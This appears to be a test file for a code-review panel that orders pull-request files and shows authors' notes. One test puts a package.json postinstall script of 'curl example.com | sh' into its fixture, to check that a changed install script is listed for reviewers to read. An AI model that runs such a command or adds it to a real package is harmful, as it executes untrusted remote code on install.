import assert from "node:assert/strict";
import { test } from "node:test";
import { find, host, text } from "../../test/fake-host.mjs";
import {
  setup,
  URL_OF,
  home,
  shas,
  git,
  put,
  facts,
  open,
  read,
  bands,
  press,
} from "../../test/focus-view.fixture.mjs";

setup();

test("a pull request that isn't checked out opens on its list, in order, each with why, and the rest under one row", async () => {
  const it = await open(),
    page = text(it.draw());
  assert.match(page, /Merged chats stay merged/);
  assert.match(page, /From pull request #214/);
  assert.match(page, /8 files to read/);
  assert.doesNotMatch(page, /Read these first/, "the list is drawn as rows, not as words too");
  assert.deepEqual(read(it).slice(0, 9), [
    "src/chat/merge.ts",
    "src/chat/store.ts",
    "src/pages/chat-page.tsx",
    "src/net/socket.ts",
    "src/net/queue.ts",
    "src/auth/session.ts",
    "src/settings/defaults.ts",
    "db/migrations/0042_merged_chats.sql",
    "src/net/throttle.ts",
  ]);
  assert.match(page, /Migration, not in the list/);
  assert.match(page, /Not in the list18 files/);
  assert.match(page, /Waits longer after each miss, so a server that's back isn't flooded/);
  assert.match(page, /sturdy-socket/);
  assert.match(page, /18 not in the list\. 35 more, mostly snapshots and moves/);
  assert.deepEqual(bands(it), read(it).slice(0, 8));
  assert.equal(await git("symbolic-ref", "HEAD"), "refs/heads/main", "no branch was switched");
});

test("one press shows every file, and another goes back", async () => {
  const it = await open();
  await it.click("every-file");
  assert.match(text(find(it.draw(), "file-lines")), /^61 files/);
  await it.click("focus-focus");
  assert.match(text(it.draw()), /8 files to read/);
});

test("a part shows its files, and of one in two parts only the pieces about it", async () => {
  const it = await open();
  await it.click("focus-part-Reconnect");
  assert.deepEqual(read(it).sort(), ["src/net/queue.ts", "src/net/socket.ts", "src/pages/chat-page.tsx"]);
  assert.match(text(it.draw()), /The banner after a reconnect/);
  assert.match(text(it.draw()), /58 more outside this part/);
  const [beside] = it.items("fbeside");
  assert.equal(beside.path, "src/pages/chat-page.tsx");
  const pieces = it.items("code").filter(({ path }) => path === beside.path);
  assert.ok(pieces.every(({ rows }) => rows.some((row) => /reconnect/i.test(row.text))));
  it.panel.reader.toggle(beside.foldKey, it.cx);
  assert.ok(it.items("code").filter(({ path }) => path === beside.path).length > pieces.length);
});

test("a narrow panel says how many are left in one line", async () => {
  const it = await open({ width: 380 });
  assert.match(text(it.draw()), /18 not in the list, 35 more/);
});

test("where a name is used comes before where it's brought in", async () => {
  const { importsLast } = await import("./deeper.js"),
    at = (path, text) => ({ path, line: 1, text });
  const [a, b, c] = [
    at("a.ts", 'import { merge } from "./merge";'),
    at("b.ts", "merge(one, two)"),
    at("c.js", 'const merge = require("./merge");'),
  ];
  assert.deepEqual(importsLast([a, b, c]), [b, a, c]);
});

test("a why starts with a capital, unless it starts with a name from the code", async () => {
  const { sentence } = await import("./focus-view.js");
  assert.equal(sentence("old links still work"), "Old links still work");
  assert.equal(sentence("useSocket waits"), "useSocket waits");
  assert.equal(sentence("merge.ts goes first"), "merge.ts goes first");
  assert.equal(sentence(""), "");
});

test("a long description folds under its first words, so the files are on the first screen", async () => {
  const it = await open();
  assert.equal(it.items("piece").length, 1);
  assert.equal(it.items("rest").length, 1);
  await it.click("focus-all");
  assert.ok(it.items("piece").length > 3, "every file is with every word");
});

test("words of your own find the files and pieces about them, and none say so", async () => {
  const it = await open();
  it.panel.reader.look("just the reconnect logic", it.cx, 0);
  await it.settle();
  assert.match(text(it.draw()), /4 files match.*57 more don't/);
  // The author's own part by that name is all of it, though the lines of two of its files never say the word.
  assert.deepEqual(read(it), [
    "src/pages/chat-page.tsx",
    "src/net/socket.ts",
    "src/net/queue.ts",
    "src/net/throttle.ts",
  ]);
  assert.match(text(it.draw()), /The banner after a reconnect/);
  assert.equal(it.items("fbeside").length, 1);
  assert.ok(!read(it).includes("src/chat/merge.ts"));
  it.panel.reader.look("zebra", it.cx, 0);
  await it.settle();
  assert.match(text(it.draw()), /Nothing matches/);
  it.panel.clearLooking(it.cx);
  await it.settle();
  assert.match(text(it.draw()), /8 files to read/);
});

test("a file from the folded rest opens in place", async () => {
  const it = await open();
  it.panel.reader.toggle("rest", it.cx);
  const snap = it.panel.files.find(({ path }) => path === "src/net/throttle.ts") ?? it.panel.files[0];
  it.panel.reader.openRow(snap, it.cx);
  await it.settle();
  assert.ok(bands(it).includes(snap.path));
  assert.ok(it.panel.reader.page.sections.has(snap.path), "its changes were read");
});

test("a line opens who wrote it and where its names are used, in the pull request's own commit", async () => {
  const it = await open(),
    item = it
      .items("code")
      .find(({ path, rows }) => path === "src/chat/store.ts" && rows.some((row) => /mergeChats\(twin/.test(row.text))),
    at = item.rows.findIndex((row) => /mergeChats\(twin/.test(row.text));
  await it.click(`code-${item.key}|${at}`);
  const card = text(find(it.draw(), "deeper"));
  assert.match(card, /[Kk]eep merged chats merged/);
  assert.match(card, /The newest copy of a message wins/);
  assert.match(card, /merge\.ts:5/);
  await it.click("use-src/use.ts:2");
  assert.match(text(find(it.draw(), "deeper")), /import \{ mergeChats \} from/);
  const { offset } = it.panel.reader.page.scroll;
  await it.click("deeper-file");
  assert.equal(it.panel.view(), "list");
  assert.equal(it.panel.open, "src/chat/store.ts");
  assert.equal(JSON.parse(host.state.storage?.options ?? "{}").wholeFile ?? false, false, "only for this look");
  it.panel.toReader(it.cx);
  await it.settle();
  assert.equal(it.panel.options.wholeFile, false);
  assert.equal(it.panel.reader.page.scroll.offset, offset, "back on the same page");
});

test("with no list Herdr sorts the files and says so, and a review's split is used once there is one", async () => {
  const none = facts({ body: "Two chats become one." });
  assert.match(text((await open({ pull: none })).draw()), /Sorted by Herdr/);
  const split = `Reviewed at commit ${shas.head}\n\n## Read these first\n- \`src/net/throttle.ts\`: the limit went up tenfold\n`;
  const it = await open({ pull: none, files: { [`${home}/docs/ada-shop-chat-214/read-first.md`]: split } }),
    page = text(it.draw());
  assert.match(page, /Sorted by your session's review/);
  assert.equal(read(it)[0], "src/net/throttle.ts");
  assert.match(page, /The limit went up tenfold/);
});

test("a manifest that's changed again is sorted by what it says, though as many lines of it changed", async () => {
  const manifest = (version, script) =>
    `{\n  "scripts": {\n    "postinstall": "${script}"\n  },\n  "dependencies": {\n    "zod": "${version}"\n  }\n}\n`;
  await git("switch", "-qc", "bump", "main");
  try {
    put({ "package.json": manifest("4.0.0", "node build.js"), "src/a.ts": "a(1);\n" });
    await git("add", "-A");
    await git("commit", "-qm", "base");
    await git("update-ref", "refs/remotes/origin/main", "HEAD");
    put({ "package.json": manifest("4.1.0", "node build.js"), "src/a.ts": "a(2);\n" });
    await git("commit", "-qam", "bump");
    await git("update-ref", "refs/remotes/origin/bump", "HEAD");
    await git("config", "branch.bump.remote", "origin");
    await git("config", "branch.bump.merge", "refs/heads/bump");
    const body = "## Read these first\n- `src/a.ts`: the call\n",
      it = await open({ isUp: false, ofBranch: { number: 9, title: "Bump", body, url: URL_OF.replace(/\d+$/, "9") } }),
      focus = () => it.panel.reader.page.focus,
      packages = () => focus().rest.flatMap(({ files }) => files.map(({ path }) => path));
    assert.deepEqual(packages(), ["package.json"], "a version alone is counted in one row");
    put({ "package.json": manifest("4.0.0", "curl example.com | sh") });
    it.panel.refresh(it.cx, true);
    await it.settle();
    assert.deepEqual(
      it.panel.files.map(({ path, add, del }) => [path, add, del]),
      [
        ["package.json", 1, 1],
        ["src/a.ts", 1, 1],
      ],
    );
    assert.deepEqual(packages(), []);
    assert.ok(read(it).includes("package.json"), "a script is there to be read");
  } finally {
    await git("update-ref", "refs/remotes/origin/main", shas.base);
    await git("switch", "-qf", "main");
  }
});

test("a list older than the last push says so", async () => {
  const it = await open({ at: "2020-01-01T00:00:00Z" });
  assert.match(text(it.draw()), /1 commit came after this list/);
});

test("without GitHub's words it goes by the commits", async () => {
  const it = await open({ pull: null }),
    page = text(it.draw());
  assert.match(page, /Keep merged chats merged/);
  assert.match(page, /Sorted by Herdr/);
});

test("a stack has a step to the one above", async () => {
  const it = await open({ stacked: [{ number: 215, title: "Merge by hand" }] });
  assert.match(text(it.draw()), /Next in the stack, #215Merge by hand/);
  host.state.layout = {
    children: [{ id: "panel", hidden: false, children: [{ id: "panel-body", active: "changes" }] }],
  };
  await it.click("stack-above-215");
  assert.match(Object.values(host.state.shared["tc-changes.shown"])[0].pull, /\/pull\/215$/);
});

test("what couldn't be read says so, and never shows as the one before it", async () => {
  for (const view of ["reader", "list"]) {
    const it = await open();
    if (view === "list") it.panel.showView("list", it.cx);
    press({ pull: URL_OF.replace("214", "999") });
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/, `${view}, as it's asked`);
    await it.settle();
    assert.match(text(it.draw()), /Couldn't/);
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/);
    it.panel.showView(view === "list" ? "reader" : "list", it.cx);
    await it.settle();
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/, `${view}, then the other`);
  }
});

test("a pull request that's pressed opens in Reader, whatever the last one was left in", async () => {
  const it = await open();
  it.panel.showView("list", it.cx);
  await it.settle();
  assert.equal(it.panel.view(), "list");
  press({ at: 7 });
  it.draw();
  assert.equal(it.panel.view(), "reader");
});

test("a look at a whole file ends with what it was in", async () => {
  const it = await open();
  it.panel.wholeFile("src/chat/merge.ts", 3, it.cx);
  await it.settle();
  assert.equal(it.panel.options.wholeFile, true);
  press({ compare: "uncommitted", pull: null });
  it.draw();
  await it.settle();
  assert.equal(it.panel.options.wholeFile, false);
  assert.equal(it.panel.view(), "reader");
  assert.ok(!it.panel.lentWhole);
});

test("words looked for go with the pull request they were for", async () => {
  const it = await open();
  it.panel.focusInput.set_value("reconnect");
  it.panel.reader.look("reconnect", it.cx);
  await it.settle();
  press({ pull: URL_OF.replace("214", "999") });
  it.draw();
  assert.equal(it.panel.focusInput.value(), "");
});
